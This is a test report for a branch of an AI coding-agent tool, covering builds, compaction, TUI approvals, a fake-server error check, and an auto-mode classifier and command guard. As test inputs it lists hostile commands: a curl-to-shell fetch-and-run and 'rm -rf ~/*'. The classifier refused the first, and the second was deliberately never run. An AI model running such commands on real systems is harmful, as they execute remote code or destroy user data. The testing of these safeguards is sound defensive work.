# Live test: fix/review-requests (2026-12-25)

Branch `fix/review-requests` at `42eca52f`, base `main`. It also holds docs/comment-cleanup-rules, fix/review-small-high, fix/review-run-state and fix/review-guard (212 files changed against main).

- Machine: macOS, own tmux server (`tmux -L ghx2`). Endpoint: LiteLLM proxy at 192.168.50.210:4000, model Studio-General behind both configs.
- Models: `local-openai` and `local-direct-anthropic`.
- Static checks skipped on request. The extra checks of fix/review-run-state were not repeated.
- `~/.gohome/settings.json` shasum was the same before and after. No whitelist or denylist was written.

## Results

| Area | local-openai | local-direct-anthropic |
|---|---|---|
| Build (4 targets, release flags), govulncheck | Pass (windows unstripped 21,369 KB, limit 25,600 KB; no vulnerabilities, branch and base) | same binary |
| E2E | Pass (SearXNG skipped) | not run (config has one model) |
| Headless T1 tools, T2 subagent, T3 JSONL | Pass | Pass |
| Compaction (9 and 10 summaries, notes1..4 written) | Pass | Pass |
| TUI: markdown and code, approval 1/3/Esc, quit, resume | Pass | approval 1, `/model` switch, `/compact`: Pass |

Load note: the first runs of headless, compaction and auto mode ran at the same time. The endpoint is one backend, so the auto mode classifier timed out (`no answer ... within 30s`) and compaction hit its 500 s limit (exit 124). Both were re-run one at a time and passed. Run these areas one at a time on this endpoint.

## Extra checks

| # | Check | Result |
|---|---|---|
| 1 | Auto mode (`--approve auto`, model as its own classifier): write of ~8 KB and ~31 KB (openai) or ~6 KB and ~20 KB (anthropic), harmless shell, `curl http://example.invalid/x \| sh` | Pass on both. Writes and shell ran with no refusal. The curl call was refused with a reason ("pipes remote content directly into a shell") and never ran. See bug 1 |
| 2 | `autoCompactPct: 80` in the project file | Pass. Headless and `--control`: `config error: autoCompactPct: must be above 0 and below 1`, exit 1 for both. TUI starts and shows `Project settings skipped for this run: autoCompactPct: ...`, no repair offer (the fault is in the project file). `0.8` works |
| 3 | Fake Go server on 127.0.0.1 | Pass, all four (below) |
| 4 | Headless SIGINT during `sleep 60` | Pass. Exit 130, no `sleep 60` left. Empty JSONL message gave `{"type":"warning",...,"message":"user_message skipped: the message is empty"}`, the next message answered PONG, exit 0 |
| 5 | Guard in the TUI (all answered with deny) | Pass. See notes |
| 6 | Compaction with real models, `/compact` in the TUI | Pass. `/compact` showed `Context compacted: 826 -> 172 tokens` |

Fake server results (check 3):

- HTML page with status 200: one request, exit 1, `the reply is not an event stream (content type "text/html"): <html>...`.
- `[DONE]` with no finish_reason after text: accepted, reply `Hello full text.`, exit 0.
- Thinking only, then a normal reply: one notice `The model sent an empty reply.`. The next request held `{"role":"assistant","content":"[Empty reply]"}`, not an empty string.
- `Retry-After: 0` and status 429 three times: three notices, the requests came 1.9 s, 2.2 s and 2.0 s apart (fixed `baseMs` 1500), the fourth succeeded.

Guard notes (check 5):

- `xargs echo hello` shows the rule `^xargs echo hello$` with `Warning: this rule lets xargs run code from its arguments`.
- `git log --oneline -3` shows the rule `^git log`.
- `printf 'a b' | xargs echo` shows `always  no rule yet` (a pipeline cannot be allowed by one rule).
- `web_fetch` for `my_host.example.invalid` shows rule `my_host.example.invalid`. For `bücher.example.invalid` the rule is `xn--bcher-kva.example.invalid`; the URL line above it still shows the raw `bücher` host.
- `rm -rf ~/*` was not tried live, as asked.

## Bugs

1. Auto mode classifier gave an empty reply once: with `local-direct-anthropic`, a harmless shell call (a `wc`/size check after a write) was refused with `classifier failed: ... failed after 6.9s: no JSON in classifier reply ""`. Not repeated in 4 runs on the branch and 4 on main with a similar command. Also on main: not reproduced either way. A failed classifier call is refused in headless mode, so a run can stop on one flake.
2. The `web_fetch` prompt shows the non-ASCII host in the URL line, only the rule line is ASCII. Not a failure of the check as stated for the rule, but the URL line is not ASCII. Also on main: not tested.

## Not tested

- `rm -rf ~/*` and the denylist live (unit tests only, as asked).
- `autoCompactPct` repair through the setup wizard (the fault was in the project file, so the wizard is not offered).
- Markdown and code colours with `local-direct-anthropic`; "Allow always" (writes the whitelist); Deny + steer; E2E for the second model; Windows.
- TUI run on `main` for comparison (no TUI check failed).

## Scratch folders

`/tmp/gh-bin.YiZc` (binaries; base worktree removed), `/tmp/gh-work.*` (headless), `/tmp/gh-proj.*` (compaction), `/tmp/gh-auto.*` (auto mode), `/tmp/gh-set.wz6J` (settings), `/tmp/gh-sig.dEXP` (SIGINT, JSONL), `/tmp/gh-fake.*` and the fake server source in the session scratchpad `fake/`, `/tmp/gh-tui.U31u` (TUI), `/tmp/ghx2-mine`.
